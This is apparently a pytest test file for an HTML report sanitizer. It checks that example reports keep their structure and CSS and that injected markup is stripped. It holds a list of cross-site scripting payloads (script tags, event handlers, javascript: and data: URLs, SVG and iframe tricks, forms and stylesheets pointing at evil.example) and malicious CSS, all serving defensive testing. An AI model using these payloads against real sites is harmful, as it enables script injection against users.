"""HTML sanitizer for the bundled example reports (needs the nh3 dependency from requirements.txt)."""
import re
from collections import Counter
from html.parser import HTMLParser
from pathlib import Path

import pytest

from app.core.report_sanitizer import ALLOWED_ATTRIBUTES, ALLOWED_TAGS, DEFAULT_TITLE, sanitize_report_html

REPORTS = sorted((Path(__file__).resolve().parents[1] / "app" / "sample_data" / "example_reports").glob("*.html"))
DOCUMENT_TAGS = {"html", "head", "meta", "title", "style", "body"}
STRUCTURE_TAGS = ("h1", "h2", "h3", "p", "span", "em", "ul", "li", "table", "thead", "tbody", "tr", "th", "td")


class _Inspect(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.tags, self.attrs, self.text, self.classes, self._skip = Counter(), [], [], [], 0

    def handle_starttag(self, tag, attrs):
        self.tags[tag] += 1
        for name, value in attrs:
            self.attrs.append((tag, name))
            if name == "class":
                self.classes.append((tag, value))
        if tag in ("style", "title"):
            self._skip += 1

    def handle_endtag(self, tag):
        if tag in ("style", "title"):
            self._skip -= 1

    def handle_data(self, data):
        if not self._skip and data.strip():
            self.text.append(" ".join(data.split()))


def _inspect(html: str) -> _Inspect:
    parser = _Inspect()
    parser.feed(html)
    parser.close()
    return parser


def _wrap(payload: str, head: str = "") -> str:
    return f"<!DOCTYPE html><html><head><meta charset=utf-8><title>t</title>{head}</head><body>{payload}<p class=\"ok\">safe</p></body></html>"


def _assert_only_allowed_markup(html: str) -> None:
    parsed = _inspect(html)
    assert set(parsed.tags) <= set(ALLOWED_TAGS) | DOCUMENT_TAGS, set(parsed.tags) - set(ALLOWED_TAGS) - DOCUMENT_TAGS
    for tag, name in parsed.attrs:
        assert (tag == "meta" and name == "charset") or name in ALLOWED_ATTRIBUTES["*"], (tag, name)
    assert html.lower().count("<style") <= 1 and html.lower().count("</style>") <= 1
    assert html.startswith("<!DOCTYPE html>")


@pytest.mark.parametrize("report", REPORTS, ids=lambda p: p.stem)
def test_bundled_report_keeps_structure_text_classes_title_and_css(report):
    raw = report.read_text(encoding="utf-8")
    out = sanitize_report_html(raw)
    before, after = _inspect(raw), _inspect(out)
    for tag in STRUCTURE_TAGS:
        assert after.tags[tag] == before.tags[tag], tag
    assert after.text == before.text
    assert Counter(after.classes) == Counter(before.classes) and after.classes
    assert re.search(r"<title>.+</title>", out) and re.search(r"<title>(.*?)</title>", out).group(1) == \
        re.search(r"<title>(.*?)</title>", raw, re.S).group(1).strip()
    original_css = "\n".join(re.findall(r"<style[^>]*>(.*?)</style>", raw, flags=re.S | re.I))
    for selector in re.findall(r"([^{}]+)\{", re.sub(r"/\*.*?\*/", " ", original_css, flags=re.S)):
        assert " ".join(selector.split()) in out, selector
    assert "<style>" in out
    _assert_only_allowed_markup(out)


MALICIOUS = {
    "script": "<script>alert(1)</script>",
    "script_mixed_case": "<ScRiPt SRC=//evil.example/x.js></sCrIpT>",
    "script_split": "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "img_onerror": "<img src=x onerror=alert(1)>",
    "onclick": '<p onclick="alert(1)" onmouseover="alert(2)">x</p>',
    "javascript_url": '<a href="javascript:alert(1)">x</a>',
    "javascript_url_entity": '<a href="&#106;avascript:alert(1)">x</a>',
    "data_url": '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    "iframe": '<iframe src="https://evil.example"></iframe>',
    "iframe_srcdoc": '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    "svg": "<svg onload=alert(1)><script>alert(2)</script></svg>",
    "svg_use": '<svg><use href="data:image/svg+xml,<svg id=x onload=alert(1)>"/></svg>',
    "math": '<math><mtext><script>alert(1)</script></mtext></math>',
    "form": '<form action="https://evil.example" method=post><input name=x><button formaction=//evil>go</button></form>',
    "object": '<object data="https://evil.example/x.swf"></object>',
    "embed": '<embed src="https://evil.example/x.swf">',
    "base": '<base href="https://evil.example/">',
    "meta_refresh": '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
    "link_stylesheet": '<link rel="stylesheet" href="https://evil.example/x.css">',
    "unsafe_attributes": '<p id=x name=y title=t style="background:url(javascript:alert(1))" data-x=1 srcdoc=x formaction=y>x</p>',
    "comment": "<!-- <script>alert(1)</script> -->",
    "template": "<template><script>alert(1)</script></template>",
    "noscript": "<noscript><p title='</noscript><script>alert(1)</script>'></noscript>",
    "textarea": "<textarea><script>alert(1)</script></textarea>",
    "title_breakout": "</title><script>alert(1)</script>",
}
FORBIDDEN = ("<script", "javascript:", "onerror", "onclick", "onload", "onmouseover", "<iframe", "<svg", "<math", "<form",
             "<object", "<embed", "<img", "<base", "<link", "http-equiv", "srcdoc", "formaction", "<input", "<button",
             "<textarea", "<template", "<noscript", "style=", "href=", "src=", "id=", "name=", "data:", "<!--")
# Payloads whose script text lives inside an element/attribute/comment that must disappear entirely. (Mangled inputs such as
# "script_split" may legitimately leave inert, escaped plain text behind, so only MARKUP is forbidden for those.)
SCRIPT_TEXT_MUST_VANISH = {"script", "script_mixed_case", "img_onerror", "onclick", "javascript_url", "javascript_url_entity",
                           "iframe_srcdoc", "svg", "svg_use", "math", "comment", "template", "textarea", "unsafe_attributes"}


@pytest.mark.parametrize("name", sorted(MALICIOUS))
def test_malicious_markup_is_removed_and_safe_content_remains(name):
    out = sanitize_report_html(_wrap(MALICIOUS[name]))
    lowered = out.lower()
    for needle in FORBIDDEN:
        assert needle not in lowered, (name, needle, out)
    if name in SCRIPT_TEXT_MUST_VANISH:
        assert "alert(" not in lowered, (name, out)
    assert '<p class="ok">safe</p>' in out
    _assert_only_allowed_markup(out)


@pytest.mark.parametrize("css", [
    "@import url(https://evil.example/x.css); p{color:red}",
    "p{background:url(javascript:alert(1))}",
    "p{width:expression(alert(1))}",
    "p{-moz-binding:url(x)}",
    "p{color:red}</style><script>alert(1)</script><style>",
    "p{position:fixed;inset:0}",
])
def test_malicious_css_in_a_style_block_is_removed_but_safe_rules_stay(css):
    out = sanitize_report_html(_wrap("", head=f"<style>{css}\nh1{{color:#123}}</style>"))
    lowered = out.lower()
    for needle in ("@import", "url(", "javascript:", "expression", "binding", "position", "<script", "alert("):
        assert needle not in lowered, (css, needle)
    assert "h1 { color: #123; }" in out
    _assert_only_allowed_markup(out)


def test_title_is_escaped_and_defaulted():
    out = sanitize_report_html("<html><head><title>&lt;script&gt;alert(1)&lt;/script&gt; \"q\"</title></head><body><p>x</p></body></html>")
    assert "<script" not in out.lower() and "&lt;script&gt;" in out
    assert f"<title>{DEFAULT_TITLE}</title>" in sanitize_report_html("<p>no title</p>")


def test_unterminated_style_block_is_dropped():
    # A parser (and a browser) treats everything after an unterminated <style> as CSS text: nothing of it may be emitted.
    out = sanitize_report_html("<html><head><style>p{color:red}</head><body><p>x</p></body></html>")
    assert "color" not in out and "<style" not in out
    _assert_only_allowed_markup(out)


def test_plain_fragment_input_still_produces_a_complete_document():
    out = sanitize_report_html("<h1>Hi</h1><table><tr><td>1</td></tr></table>")
    assert "<h1>Hi</h1>" in out and "<td>1</td>" in out and out.startswith("<!DOCTYPE html>")
